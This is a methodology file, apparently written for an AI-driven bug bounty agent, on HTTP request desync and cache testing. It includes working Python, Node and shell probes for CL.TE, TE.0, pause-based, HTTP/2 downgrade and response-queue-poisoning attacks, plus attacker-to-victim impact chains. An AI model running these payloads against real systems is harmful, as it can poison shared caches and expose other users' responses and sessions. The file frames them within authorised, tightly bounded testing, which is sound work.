---
name: http-desync-and-cache
category: methodology
description: Methodology for request desync and cache work - a parser-pair decision tree, the framing algebra frontier from TE.0 through trailers and HTTP/2 downgrade, Expect and pause abuse, response queue poisoning as its own class, cache key and rule divergence, byte-level evidence, and blast-radius stop rules that keep a shared connection safe.
depends_on: []
---

# HTTP Desync and Cache

Desync is a disagreement between two parsers about where a request ends. Cache is a disagreement
between two components about which bytes are the key. They meet because a desync lets you choose bytes
one component frames and another does not, and a cache turns that choice into a stored object. Both are
tested with one-variable differentials: one byte changed, two consumers, two outcomes.

Both can damage production: a desync lives on a connection shared with real users and a cache is shared
by definition, so the safety rules are part of the method, not an appendix. A test that cannot be made
safe ends as a recorded blocked verdict.

## Ownership boundary

| Question | Owner |
|---|---|
| Variant catalogue: which framing families exist, exact CL.TE/TE.CL/TE.TE/CL.0/0.CL bytes | `http-request-smuggling` |
| Abstract one-variable differential across any two parsers | `parser-differential-kit` |
| HPACK confusion, h2c deep dive, stream state | `http2-desync` |
| Unkeyed-input discovery and key normalization once a route is proven | `cache-poisoning` |
| Key-versus-routing differential and authenticated cross-user read | `web-cache-deception` |
| Single-packet synchronization and connection-reuse race windows | `race-conditions` |
| Bare CR/LF and obs-fold as standalone header injection | `crlf-injection`, `header-injection` |

This file owns the decision tree, the framing algebra frontier, response queue poisoning, cache
interplay, in-image execution and the blast-radius rules. Exact bytes for the classic variant ladder are
`http-request-smuggling` Test 1 to Test 4; they are cited here, not restated. Deeper reference:
`references/framing-algebra.md` for full blocks and offset arithmetic,
`references/cache-interplay-and-safety.md` for CDN and framework-cache detail.

## When to Use

Use when at least two hold:

- Headers imply two implementations: a CDN or balancer banner plus an origin banner, a `Via` chain,
  different `400` bodies, or a cache header (`Age`, `X-Cache`).
- HTTP/2 terminates somewhere while an internal hop speaks HTTP/1.1, or the reverse.
- Captured traffic shows real framing: `Content-Length`, chunked bodies, a body on a bodyless method,
  or `Expect`.
- A cacheable path exists that you can address safely, and a second connection or test account is
  available as the victim.

Do not start when:

- One implementation, no cache, no internal hop: one parser cannot disagree with itself, so the output
  is a pass, not a probe.
- The only surface is the main page, login or checkout, where a poisoned entry or leaked response
  reaches real users. Record blocked.
- The program forbids state change or cross-user effects, or you have no second connection or test
  account: either the class is untestable or it proves only a parser difference.
- You would rely on a tool the image lacks. Read the execution section first.

## Inputs

| Input | Source | Decides |
|---|---|---|
| Parser-pair hypothesis | `recon_run`, `list_assets`, two requests differing in framing | Which probe family is worth sending |
| Captured client traffic | `traffic_search` by host, `traffic_get`, `traffic_blob` | Byte baseline: method, headers, cookies |
| Shared connection plus victim | A socket you control, plus a second socket or `obsidra_test_account` session | Whether a queue effect is observable, and who the victim is |
| Scope and endpoint rules | `program_intel`, scope rows, `add_intent` for the lane | What you may change; which path absorbs probes |
| Cache facts | `Age`, `X-Cache`, `CF-Cache-Status`, `Vary`, then a clean refetch | Whether the effect is cacheable, and on which key |

Record the hypothesis first: hops, suspected pair, endpoint, one variable changed.

## Mechanism table

The method-level mechanisms below are this file's; the variant bytes for each framing row are
`http-request-smuggling` Test 1 to Test 4.

| Mechanism | The assumption that breaks | What you observe | First test |
|---|---|---|---|
| CL.TE direction | Both hops count the body by `Content-Length` | The chunked hop waits for a terminator the other trimmed | Test 3 |
| TE.CL direction | Both hops frame the body as chunked | Inverted delay, or a prefix on the next response | Test 3 |
| Obfuscation collapse | `Transfer-Encoding` reads the same to both parsers | One hop drops the header; the pair becomes CL.TE or TE.CL | Test 3 |
| Implicit zero body | A body on a bodyless or early-answer path is consumed | Body bytes become the next origin request | Test 3 |
| TE.0 frontier | TE without CL implies no body to the edge | One hop emits a body where the other reads zero | Test 2 |
| Trailer parsing | Trailer areas are inert after the final chunk | A trailer arrives as a header, or starts a request | Test 2 |
| H2 translation | H2 framing survives the downgrade | The origin's H1.1 parser sees bytes the edge called DATA | Test 7 |
| Pause | Both hops time out together | One hop stops reading while the other keeps the bytes | Test 4 |
| Response queue poisoning | The front end keeps request-to-response mapping | A foreign response arrives, then a stable off-by-one | Test 5 |
| Cache key/rule divergence | Cache and origin parse the same URL | One parser ends the cacheable path where the other continues | Test 6 |
| Negative caching | Errors are not stored | A `404`, `421`, `501` or `505` gets an `Age` of its own | Test 6 |

## Probe harness

The image has no Burp, no HTTP Request Smuggler extension, no `smuggler.py`, no `h2csmuggler`, no
`http-garden`, and no Turbo Intruder. The path is `python3` stdlib sockets for raw HTTP/1.1, `node` 20
built-in `http2` for malformed H2, `printf` piped into `nc` (netcat-openbsd) for one cleartext probe, and
`curl` plus `traffic_search`/`traffic_get`/`traffic_blob` for baseline, control and transcript, bound with
`bind_finding_traffic`.

Rules: one socket per experiment, a unique marker per request, explicit `\r\n`, timed reads printed with
`repr()`, no library that re-frames, and a close on proof. If recording is off, say so and keep the local
`repr()` transcript; never paste another user's content, a status line suffices. The harness below is
reused by every test.

```python
import socket, ssl, time

HOST, PORT = "target.example", 443
MARK = "obs-9f3a"
CTX = ssl.create_default_context()

def conn(host=HOST, port=PORT, timeout=10):
    s = socket.create_connection((host, port), timeout=timeout)
    return CTX.wrap_socket(s, server_hostname=host) if port == 443 else s

def send_recv(sock, data, wait=1.0, read=65535):
    """Write raw bytes, sleep to let the peer answer, then return what arrived."""
    sock.sendall(data)
    time.sleep(wait)
    sock.settimeout(6)
    try:
        return sock.recv(read)
    except socket.timeout:
        return b"<no bytes before timeout>"

def req(method, path, headers=(), body=b"", mark=MARK):
    """A raw HTTP/1.1 request with exact CRLF; no library will rewrite it."""
    lines = [f"{method} /{mark}{path} HTTP/1.1", f"Host: {HOST}"]
    lines += [f"{k}: {v}" for k, v in headers]
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body

print(repr(send_recv(conn(), req("GET", "", [("Connection", "close")]))))
```

## Test 1: Topology and parser-pair inventory

Cheap requests first. A hidden hop shows as a different `Server` or `Via` on a malformed request than on
a clean one, or as the malformed request's own `400`/`501` body. Identify the pair before sending a
dangerous byte.

```bash
T=https://target.example
# Clean request and its headers.
curl -sS -D /tmp/ds_clean.hdr -o /dev/null -w 'clean %{http_code}\n' "$T/"
# Malformed request line: a strict front end answers 400/501 itself, a permissive one forwards.
curl -sS -D /tmp/ds_odd.hdr -o /tmp/ds_odd.body -w 'odd %{http_code}\n' \
  -X "OBSMETHOD" "$T/" -H 'Host: target.example'
# Expect handling: 417 means this parser implements Expect; a bare 100 means it does not gate.
curl -sS -o /dev/null -w 'expect %{http_code}\n' -X POST "$T/" \
  -H 'Host: target.example' -H 'Expect: asdf' --data-binary 'x'
# Alt-Svc / ALPN h2 in front of an H1.1 origin marks a downgrade boundary.
grep -iE '^(server|via|alt-svc|x-cache|age|cf-cache-status):' /tmp/ds_clean.hdr /tmp/ds_odd.hdr
# h2c cleartext upgrade on the plaintext port: 101 means the upgrade path exists.
curl -sS -o /dev/null -w 'h2c %{http_code}\n' --http1.1 "http://target.example/" \
  -H 'Connection: Upgrade, HTTP2-Settings' -H 'Upgrade: h2c' \
  -H 'HTTP2-Settings: AAMAAABkAAQAAP__'
```

| Observation | Reading |
|---|---|
| Different `Server`/`Via` on the malformed request | Two hops; the odd request reached the second parser |
| `501`/`505` on the odd request line | A strict parser at the edge, not necessarily the origin |
| `417` on `Expect: asdf` | The answering hop implements `Expect` and may wait on it |
| `101`, or `alt-svc: h2` with ALPN h2 | A downgrade boundary; H2 tests apply (Test 7) |
| `Age`/`X-Cache` changes on refetch | A shared cache; cache tests apply (Test 6) |
| The response ends only when you close the socket | A hop is waiting for bytes the other never sent |

## Test 2: Framing algebra frontier

Each row is an assumption, the bytes that break it, and the confirming signal. The classic CL.TE, TE.CL,
TE.TE and CL.0 bytes live in `http-request-smuggling` Test 1 to Test 3; this table is the frontier those
tests do not cover.

| Variant (assumption broken) | Canonical probe bytes | Confirming signal |
|---|---|---|
| TE.0 (TE implies a body) | `OPTIONS`, `TE: chunked`, hex size, two blank lines after the final `0` | One hop sends a body; the other reads zero |
| 0.CL (front end forwards an uncounted body) | Bodyless at the edge, `Content-Length` seen only by the origin | Origin waits for bytes from the next request |
| Expect-based (`Expect` inert) | `Expect: 100-continue`, then `Expect: y 100-continue` | `100 Continue`; a bodyless request gains a body |
| Double desync (0.CL not weaponisable) | Request 1 ends a 0.CL shape; request 2 is a CL.0 of the offset | The pair becomes a reliable CL.0 prefix |
| CRLF-powered CL.TE (no header injection) | `%0d%0aTransfer-Encoding: chunked` in a path or cookie, plus a chunked body | Edge sees `Content-Length`, origin sees chunked |
| TE.TR / TR.MRG (trailers inert) | Chunked body ending `0\r\nX-Trailer: v\r\n\r\n` | A trailer arrives as a header, or starts a request |
| TRAIL.TERM (trailers parsed alike) | `0\r\n\r\n` with a lone `\n` in the trailer area | One hop ignores the bare LF, the other ends a line |
| Funky chunks (CL/TE confusion needed) | `2;\nxx\r\n45\r\n0\r\n\r\nGET /two...`; `5\r\nAAAAA\rX2\r\n45\r\n...` | Boundaries differ with no CL/TE conflict |
| 2026 families (clean request safe) | HTTP/1.0 plus `TE: gzip`; `multipart/byteranges` as CL.0; duplicate matching `Content-Length`; `CONNECT` trailing bytes | CL.0 shape no proxy flags; `505` proves a parser |

A browser-powered desync cannot use header obfuscation, so TE.TE drops out of that route; a pause-based
probe makes the delay the disagreement instead (Test 4), and the browser payload blocks themselves are
`http-request-smuggling`. Chunk sizes are hex and every `Content-Length` is computed from the bytes
actually sent, never from what a library would send.

```python
# TE.0: OPTIONS with TE and a hex-sized body that one hop reads and another treats as next request.
te0 = (b"OPTIONS /obs-te0 HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
       b"Transfer-Encoding: chunked\r\n\r\n"
       b"2\r\nA\r\n"                 # a body the edge may not expect
       b"0\r\n\r\n"                  # terminator, then a second blank line
       b"GET /obs-te0-inner HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n")
print(repr(send_recv(conn(), te0)))

# Trailer handling: the trailer area must not become a header or a request.
tr = (b"POST /obs-tr HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
      b"Transfer-Encoding: chunked\r\n\r\n"
      b"5\r\nHELLO\r\n0\r\nX-Obs-Trailer: " + MARK.encode() + b"\r\n\r\n")
print(repr(send_recv(conn(), tr)))

# Expect: a body sent without waiting tells you whether the hop gates on 100-continue.
exp = (b"POST /obs-exp HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
       b"Content-Length: 6\r\nExpect: 100-continue\r\n\r\nOBS-06")
print(repr(send_recv(conn(), exp)))
```

Reading it:

- A second status line or a request-looking string in one body: two responses for one request, or a
  tunnel. Check the nested-response shape before anything else.
- A `0` that ends the exchange early while the inner request is never answered: the trailing bytes were
  consumed as the next request by one hop only. That is a queue effect; go to Test 5.
- A trailer value reflected as a header: trailer parsing differs. Do not escalate until you name which
  hop parses trailers.
- A bare `100 Continue` and then your body parsed as a request: an `Expect` that is inert on one hop.
  The variant ladder here is TE.0-shaped; re-run with one variable.

## Test 3: One framing differential, one variable

The direction question is answered with timing first: the safest probe, and it needs no state change.
Send a request whose framing two hops must interpret differently, wait, read, then send an ordinary
request on the same socket and compare.

```python
s = conn()
# CL: 4 with a chunked body that never reaches its terminator. If the origin is the TE hop,
# it waits for bytes the edge did not classify as chunked.
first = (b"POST /obs-1a HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
         b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n"
         b"1\r\nA\r\n")             # one chunk; no 0 terminator
t0 = time.time()
got = send_recv(s, first, wait=0.5)
print(round(time.time() - t0, 3), repr(got))
# The second request on the same socket: a shifted block or an answered-previous response is a signal.
print(repr(send_recv(s, req("GET", "-2", [("Connection", "close")]), wait=0.0)))
s.close()
```

```bash
# A single cleartext probe, when TLS or a client library is in the way.
printf 'POST /obs-nc HTTP/1.1\r\nHost: t\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\n' \
  | nc -w 8 t 80
```

Reading it, in order:

| Answer | Reading and next move |
|---|---|
| `400`/`417`/`501`/`505`, or no change | Topology or a wrong variable, not a finding. Try the sibling hop |
| Delay or timeout | One hop waits for a body the other finished. Re-run with a terminating body |
| Next response answers the previous request | A queue effect. One victim request, then Test 5 |
| Marker echo or a second status line in one body | Two responses for one request, or a tunnel |
| Cache header moves on a refetch you did not send | A shared key holds your effect. Test 6 before more probes |

Kill client artefacts first: a library may fix `Content-Length` (raw python bytes only), pipelining fakes
extra responses (one request, read, then the next), a proxy may re-frame (probe the edge), and a WAF page
is not the origin. Elimination order: `Expect`, timeout, differential echo, rewrite measurement (raise
bytes to a hop's header limit and see whether the limit moves by that length), nested-response check,
victim pattern. Later stages invalidate earlier ones.

## Test 4: Pause-based desync

A pause forces the disagreement without any malformed header: send a request in two writes, wait long
enough for the first hop to decide the body ended, then complete it. The hop that re-frames reads the
rest as a new request.

```python
s = conn()
head = (b"POST /obs-pause HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
        b"Content-Length: 20\r\n\r\n")
s.sendall(head + b"OBS-")
time.sleep(6)                       # longer than the front end's body read timeout
rest = b"SMUGGLED-GET /obs-pause-inner HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n"
s.sendall(rest)
print(repr(send_recv(s, b"", wait=1.0)))
print(repr(send_recv(s, req("GET", "-after", [("Connection", "close")]), wait=0.0)))
s.close()
```

Reading it: the inner path appearing in the next response, or a delay followed by a shifted response,
means one hop stopped reading while the other kept the bytes. A uniform timeout with no shift is a
negative, and a client-side timeout is not a server-side one; record which side expired.

## Test 5: Response queue poisoning, bounded

RQP poisons the response stream: the response produced for someone else's request reaches you, or yours
reaches them, because the front end lost the request-to-response mapping. It is a separate finding from
the primitives, with its own impact and proof.

| Class | Crossed and observed | Owner |
|---|---|---|
| Request hijacking | Your bytes become someone else's request; a victim request in your exchange | `http-request-smuggling` |
| Tunnelling | Two responses in one; nested status line or header block in a body | `http2-desync` for H2; H1 over-read here |
| Response queue poisoning | Mapping; a foreign response, then a stable off-by-one | This file |
| Cache poisoning | Cached bytes for one key; `Age`/HIT on a fetch you never poisoned | `cache-poisoning`; desync route here |

Prerequisites, all four: a primitive that leaves bytes the origin parses as a request; cross-client reuse
between front end and origin (prove by behaviour, for example a partial request leaves the connection
usable); a distinguishable smuggled response; a read window where your own response arrives first and the
next is the queued one.

```python
s = conn()
# Poison with a unique marker path and confirm the shift with ONE ordinary request.
inner = (b"GET /obs-rqp-9f3a HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n")
poison = (b"POST /obs-rqp HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n"
          b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n"
          b"0\r\n\r\n" + inner)
print("poison", repr(send_recv(s, poison, wait=1.0)))
print("mine  ", repr(send_recv(s, req("GET", "-mine"), wait=0.0)))   # your own response
print("queued", repr(send_recv(s, b"", wait=0.0)))                    # one foreign read, then close
s.close()
```

The dangling-byte variant removes the race that usually kills RQP: send an inner request whose declared
body is exactly one byte short (`Content-Length: N+1` with N body bytes). The victim's next request
supplies the missing byte and the remainder parses as a fresh request, so the queue shifts once,
deterministically, and repeats. It works best where the back end is method-agnostic, since a `G`
completing a body is not special.

Bound the victim step at five requests total: the poison, your own response, one foreign read, one
confirmation, stop. Never read past the bounded proof: continuous capture of users' traffic turns an
authorised test into an incident. If the queue serves real-user traffic, stop and retain nothing.

## Test 6: Cache interplay

A desync effect is cacheable when the smuggled request targets a cacheable key and the cache stores the
response. Ask four questions in order.

```bash
T=https://target.example
# 1. Is the key cacheable? Two fetches, with a buster inside the query for your own safety.
for i in 1 2; do
  curl -sS -o /dev/null -D /tmp/ds_c.$i -w "req$i %{http_code} %{time_total}\n" \
    "$T/static/app.css?cb=ds$i"
  sleep 1
done
grep -iE '^(age|x-cache|cf-cache-status|x-served-by|cache-control|vary):' /tmp/ds_c.1 /tmp/ds_c.2
# 2. Does the smuggled path decide the key? Seed the inner request's path, then fetch it cleanly.
curl -sS -o /dev/null -w 'clean %{http_code}\n' "$T/static/app.css"
grep -iE '^(age|x-cache|cf-cache-status):' /tmp/ds_c.2
# 3. Does the effect survive a fetch that never saw the poison? That fetch is the proof.
curl -sS -D - -o /dev/null "$T/static/app.css" | grep -iE '^(age|x-cache|cf-cache-status):'
```

```python
# Does the query sit inside the key? Identical bodies with different busters mean no.
a = req("GET", "/static/app.css?cb=alpha", [("Connection", "close")])
b = req("GET", "/static/app.css?cb=beta", [("Connection", "close")])
ra, rb = send_recv(conn(), a), send_recv(conn(), b)
print("query-keyed:", ra.split(b"\r\n\r\n")[-1] != rb.split(b"\r\n\r\n")[-1])
```

1. **Is the key cacheable?** Fetch twice and read status headers. Static extensions, asset hosts and
   framework data routes are the usual yes.
2. **Can you choose the key from inside a smuggled request?** The smuggled request's path and query
   decide the key, not the carrier's: a static asset path beats the page you are on.
3. **Does it survive a clean fetch?** Fetch without cookies and without the poison. A `HIT` with `Age` on
   a fetch that never saw your bytes is the artefact; a `MISS` is a lead.
4. **Which way does harm point?** Poisoning harms everyone who requests that key: the body is
   attacker-chosen. Deception harms one victim whose private response is stored under a key you can
   fetch. Mixing the two is the most common cache rejection.

Negative caching is easy to misuse: a `404`, `421`, `501` or `505` the desync induces can itself be
cached, so check an error's `Age` before calling the effect a denial of service only. The storage layer
can also honour selective exclusions: a `Cache-Control: no-cache="Header-Name"` source response stores
the body while dropping that header, which turns a header-based control into a cached-body finding.
RQP and cache interact at the blast-radius layer: the shift is not cacheable, but an injected request can
inject a cached entry, and the entry makes a one-time effect persistent and mass.

## Test 7: HTTP/2 downgrade and h2c

HTTP/2 cannot carry chunked framing, so the downgrade is where the bytes are manufactured. Drive the
frames yourself: a normal client will not let DATA disagree with `content-length`.

```bash
# h2c cleartext upgrade: 101 means the upgrade path exists and can bypass TLS-only edge rules.
curl -sS -o /dev/null -w 'h2c %{http_code}\n' --http1.1 "http://target.example/" \
  -H 'Connection: Upgrade, HTTP2-Settings' -H 'Upgrade: h2c' \
  -H 'HTTP2-Settings: AAMAAABkAAQAAP__'
```

```javascript
const http2 = require("http2");
const s = http2.connect("https://example.target");
const r = s.request({":method": "POST", ":path": "/obs-h2",
  "content-length": "8"});                     // claim 8 bytes, send more
r.write("0\r\n\r\nGET /obs-h2-probe HTTP/1.1\r\nHost: example.target\r\n\r\n");
r.end();
r.on("response", (h) => console.log(h));
r.on("data", (d) => process.stdout.write(d));
r.on("end", () => s.close());
```

Reading it: an origin response naming `/obs-h2-probe` means the downgrade manufactured an H1.1 request
from DATA. A compliance `400` on a `transfer-encoding` header does not settle the surface, because the
downgrade is not required to accept it. The sibling family is pseudo-header injection: CRLF or a lone LF
inside `:path` or `:authority`, or a header-name carrying a colon, which the translation emits as a
manufactured request line or header. `101` on h2c is a topology finding on its own; hand the deep H2 work
to `http2-desync`.

## Test 8: Bounded victim step and stop

One victim request, one extra read, then close. The victim is your own second connection or a test
account, never a real user. Use the raw block below when you need bytes a client would re-frame.

```http
POST /obs-victim HTTP/1.1
Host: target.example
Content-Length: 20
Transfer-Encoding: chunked

0

GET /obs-victim-inner HTTP/1.1
Host: target.example
```

```bash
# The same shape through a socket, with a second connection as the "victim" and a hard stop.
python3 - <<'PY'
import socket, ssl, time
HOST, PORT, MARK = "target.example", 443, "obs-victim-9f3a"
ctx = ssl.create_default_context()
def c():
    return ctx.wrap_socket(socket.create_connection((HOST, PORT), timeout=10), server_hostname=HOST)
att = c(); att.sendall((f"POST /{MARK} HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: 4\r\n"
                        "Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n"
                        f"GET /{MARK}-inner HTTP/1.1\r\nHost: {HOST}\r\n\r\n").encode())
time.sleep(1); att.settimeout(6)
print("attacker", repr(att.recv(65535)))
vic = c(); vic.sendall(f"GET / HTTP/1.1\r\nHost: {HOST}\r\n\r\n".encode())
time.sleep(1); vic.settimeout(6)
print("victim", repr(vic.recv(65535)))   # ONE read, then close both
att.close(); vic.close()
PY
```

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **A second parser?** Identical headers and error shapes for the framing differential mean no hop and no
   cache: record a clean pass and leave the class.
2. **Which framing dimension?** `Content-Length`, chunked framing, implicit zero body, or H2 stream
   length. The bytes must be ones a hop honours and another ignores or redefines.
3. **One family, one variable.** `Expect` first, then timeout, then differential echo, then the frontier
   rows. Never open with a queue-poisoning payload.
4. **Read the response as an answer, not hit or miss** using the Test 3 table: no change means topology or
   a wrong variable; a delay means one hop waits; an answered-previous response means a queue effect.
5. **Cache effect?** If a cache header moves on a refetch you did not send, Test 6 runs before any more
   probes.
6. **Victim effect?** Only after the differential pair exists, one bounded victim step, then stop.
7. **Safety holds?** If not, record blocked with the reopen condition instead of probing a real-user key.

## Validation

1. Prove the differential pair byte for byte: same request, one variable, two behaviours, in one
   transcript.
2. Prove the pair identity: two fingerprints, or one hop answering with another's error shape, without a
   dangerous byte.
3. Prove the server-side effect: the smuggled request ran (marker path, nested status line) or the queue
   shifted (an answered-previous response).
4. Prove victim impact with a control: a second socket or test account got a response or cached object it
   did not request, and the control request without the poison does not reproduce it.
5. Confirm replay: the marker path and framing are recorded, and the effect reproduces on a second
   bounded attempt without touching a real user.

## False positives

- A delay with nothing else: a candidate, not smuggling.
- Two responses when your client sent two requests: pipelining, not a queue effect.
- A library that recomputed `Content-Length`: the origin never saw bad framing.
- A marker reflected in your own response: reflection is not a smuggled request.
- A `MISS`, a repeated `400` after a malformed probe, or anything that disappears when connection reuse
  is disabled: a first observation only.
- A WAF block page or a `429` after mitigation turned on: the target did not become vulnerable.
- A cache `HIT` on a key with a buster inside it: your fetch, not a poisoned entry.
- Another user's content read past the bounded step: that is an incident, not a stronger proof.

## Chain to impact

**Desync to cache poisoning to mass XSS.** An inner `GET` to a JavaScript path is stored under the key
every user requests, and the body is attacker-chosen; one request then serves the payload to all
visitors. The stored-payload half is `cache-poisoning`; the desync route is this file.

**Desync to request hijacking to account takeover.** A smuggled request captures a victim's request
bytes, including a session cookie, or reuses that cookie on an attacker-controlled path. The victim step
must stay bounded: one capture proves the class; more is an incident.

**Desync to response queue poisoning to cross-user data.** A foreign response reaches the tester, then a
stable off-by-one repeats; the class is proven by whose response reached whom, not by volume.

**Desync to cache deception to authenticated data.** A victim's authenticated response is stored under a
key the tester can fetch; `web-cache-deception` owns the key-versus-routing differential.

**H2 downgrade to request smuggling.** DATA frames become an H1.1 request at the origin, and the same
impact chain follows from there.

## Evidence bar

A finding needs five artefacts; missing one downgrades it to a lead.

| Artefact | What it must show | Source |
|---|---|---|
| Differential pair | Same request, one variable, two behaviours, byte for byte | Local `repr()` transcript; `traffic_get` |
| Parser-pair identity | Two fingerprints, or one hop answering with another's error shape | Clean and malformed bodies |
| Server-side effect | The smuggled request ran or the queue shifted: marker path, nested status line, changed follow-up | The bounded victim step |
| Victim-impact proof | Which party got which response or cached object, with a control that does not reproduce it | Second socket, test account, clean fetch |
| Transcript | Raw request and response bytes, with timestamps and the marker | `traffic_blob`/`traffic_get`; local transcript |

Leads only, never findings: a timeout; a `400`/`417`/`501`/`505`; two responses when your client sent two
requests; a marker reflected in your own response; a `MISS`; a repeated error after a malformed probe;
anything that disappears when reuse is disabled. Each is a first observation, rejected at triage as the
finding itself.

## Platform execution path

1. `chain-building` with `vulnclass="http-request-smuggling"` for the chain skeleton and proof bar;
   pass `text` with the feature description when a name does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` to confirm every host and port is in
   scope and the class is payable; `action="detail"` when severity or policy is contested.
3. `traffic_search` with `host` and `body_contains` (a framing header, the marker, an origin error
   string) for the request that already reached the parser; `traffic_get` with the row `id`; then
   `traffic_blob` with the `hash` when a body was truncated. Raw socket bytes are not in the store, so
   keep the local `repr()` transcript as the primary artefact.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when a victim identity is
   needed, and `action="list"` with `reveal=true` only for replay; only accounts you own are victim
   material. `action="delete"` at the end.
5. `browser_session` `action="open"`, `action="navigate"` to the attacker page for the browser variant,
   `action="checkpoint"` and `action="screenshot"` for evidence, `action="har"` when pooled request order
   matters.
6. `oob_create` with a `purpose` and short `ttl_minutes` when the only signal is blind; read `configured`
   first, then `oob_hits` with `token`, `after_id` and `wait_seconds` until a hit or the budget ends.
7. `insert_assets` for the parser-pair surface: one `endpoint` asset with `url`, upper-case `method`, and
   `params` entries as `{location, name, value, type}`; insert the cache or origin host as a `service`
   asset only when a probe proved it.
8. `record_fact` once per endpoint: `summary` the conclusion, `detail` the variant, exact bytes and pair
   fingerprints, `evidence` the one line with the delay or inner-response path, `confidence` `observed`
   or `inferred`. A blocked lane is a fact with its reopen condition, not silence.
9. `report_finding` with `vulnclass`, a title-style `name` within 96 characters, `severity`, `summary`,
   `evidence`, `description` (which parsers disagree and on what), `impact` (what was reached, whose
   bytes were captured) and `remediation`; `traffic_refs` roles `baseline`, `proof`, `verification`,
   `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` and the verified refs; then
    `get_finding_traffic` and `update_finding_report` with the `evidence_version` actually read;
    `list_findings` or `list_task_findings` first to avoid a duplicate family.
11. `honeypot_check` before a sweep on an unfamiliar host; `update_finding_escalation` and
    `confirm_finding_escalation` when the chain reaches another user's data.

## Worked example (shape, not a target)

An edge answers with its own banner and forwards to an origin whose error page is another product. Two
hops, one cache header, so this skill applies.

1. Inventory: the clean request gets the edge banner; `Host: x/y` gets a `400` body signed by the origin.
   Two parsers confirmed without a dangerous byte.
2. Hypothesis: edge uses `Content-Length`, origin uses chunked. Family: CL.TE timeout.
3. Probe: `POST /obs-1a` with `CL: 4`, `TE: chunked`, body `1\r\nA\r\n`. The reply comes after about five
   seconds as `400`: the origin waited for a terminator the edge did not forward. A `CL: 7` variant
   delays longer, which is the one-variable check.
4. Bounded effect: on a second socket, send the inner `GET /obs-1b-probe` followed by one ordinary
   request; the next response is a `404` naming `/obs-1b-probe`, which no client sent. Queue effect
   confirmed; stop here.
5. Cache: `GET /static/obs-1c.js` twice; `Age` present. The cache raises blast radius, so the test stays
   on static content and stops before a second key. The stored-payload half goes to `cache-poisoning`.

## Blast-radius safety and stop rules

1. Choose an unimportant endpoint: a probe that poisons a cache entry or shifts a queue on the main page
   reaches users you were authorised to learn about, not to affect.
2. Follow shared-connection etiquette: your own socket, your own marker, no reuse of a browser's or a
   user's connection, a close after the proof. Attribution separates your response from a stranger's.
3. Bound the victim step to one request and one extra read, then close the socket.
4. Accept the cache-buster caveat. A buster in the query keeps your own fetch off the poisoned key and
   can make the test fail; if the buster is inside the key, a clean fetch without it is the only proof of
   production impact. If the cache is framework-internal and no buster is possible, poisoning the live
   key affects real users: stop, record blocked.
5. Never poison or capture a live user's session. A documented CRLF/CL.TE desync on a profile-update
   endpoint logged real users into the tester's own account, and on a retail target users fought over the
   tester's shopping cart.
6. Stop on any sign of real-user impact: a foreign session identifier, another tenant's object, a
   response naming a person, or a cache entry fetched by something you did not send. Stop, retain
   nothing, report the class with the window.

Stop rules: after the differential pair exists, stop probing that payload; after one queue shift, do not
seek a second foreign response; after one clean-fetch cache proof, do not poison a second key; on the
first unexplained block or `429`, stop and record it, since a mitigation turning on is not a target
becoming vulnerable; after twenty probes on one endpoint, record what the lane learned.

When a safe test is impossible, the verdict is a recorded blocked fact, not silence:
`record_fact(summary="desync lane blocked: cache serves the live main-page key and no isolation
exists", detail="probe ready; no buster can sit inside the key; testing would poison real users",
confidence="observed")`. Reopen with a staging host, isolated key or approval.

## Anti-Patterns

- Reporting a delay as smuggling. A delay is a candidate, not a proof.
- Calling a second response on a socket smuggling when your client pipelined two requests.
- Letting a library fix `Content-Length`, then claiming the origin accepted bad framing.
- Removing the cache buster "to prove production impact": never required, always risky.
- Probing login, checkout or the main page because it is the only path you found.
- Reading a full foreign response because "it proves the queue effect"; one status line is proof, a
  mailbox is an incident.
- Testing only `POST` and one dimension; TE.0 and CL.0 live on bodyless, early-response paths.
- Treating an H2 surface as settled because a compliant endpoint rejects `transfer-encoding`; the
  downgrade is where the bytes are manufactured.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-004` | Parser and semantic ambiguity dominated the 2024 technique index, with protocol-level smuggling and TE.0 as live classes, and records that a researcher judged TE.0 unexploitable and was wrong. A framing family is retired by a probe, not by reasoning: the frontier table and the one-variable ladder. |
| `vendor-005` | The 2025 index names malformed-chunk desync and parser differentials among its nominations and argues for channel-first testing: enumerate every observable before declaring a framing surface dead. Basis of the bounded victim read and the evidence bar. |
| `vendor-001` | Cache key and cache rule are computed by a different URL parser than the origin's router, so one delimiter can end the cacheable path for the cache while the origin routes deeper. Basis of the key-versus-rule divergence in Test 6. |
| `vendor-009` | A path-prefix cache rule plus a CDN that did not decode `%2F..%2F` while the origin did stored an authenticated response under a fetchable key. Basis of the clean-fetch proof and the deception branch. |
| `synack-024` | A cache keys only some request parts, so any reflected parameter outside the key is an injection point served to other clients, and cache-busters fail on many CDNs. Basis of the buster caveat in the safety rules. |
| `vendor-028` | A source response using `Cache-Control: no-cache="Header-Name"` stored the body while dropping that header on the cached copy, so a header-based control did not survive caching. Basis of the selective-exclusion sentence in Test 6. |

## Handoff

| Directory | What it owns after this skill |
|---|---|
| `http-request-smuggling` | Class catalogue: mechanisms, pair matrix, browser payload blocks, exact variant bytes |
| `http2-desync` | HPACK confusion, the h2c deep dive, H2 disagreement surfaces |
| `cache-poisoning` | Unkeyed-input discovery and key normalisation once the route is proven |
| `web-cache-deception` | Key-vs-routing differential, delimiter class, CDN matrices |
| `race-conditions` | Single-packet synchronisation and connection-reuse race windows |
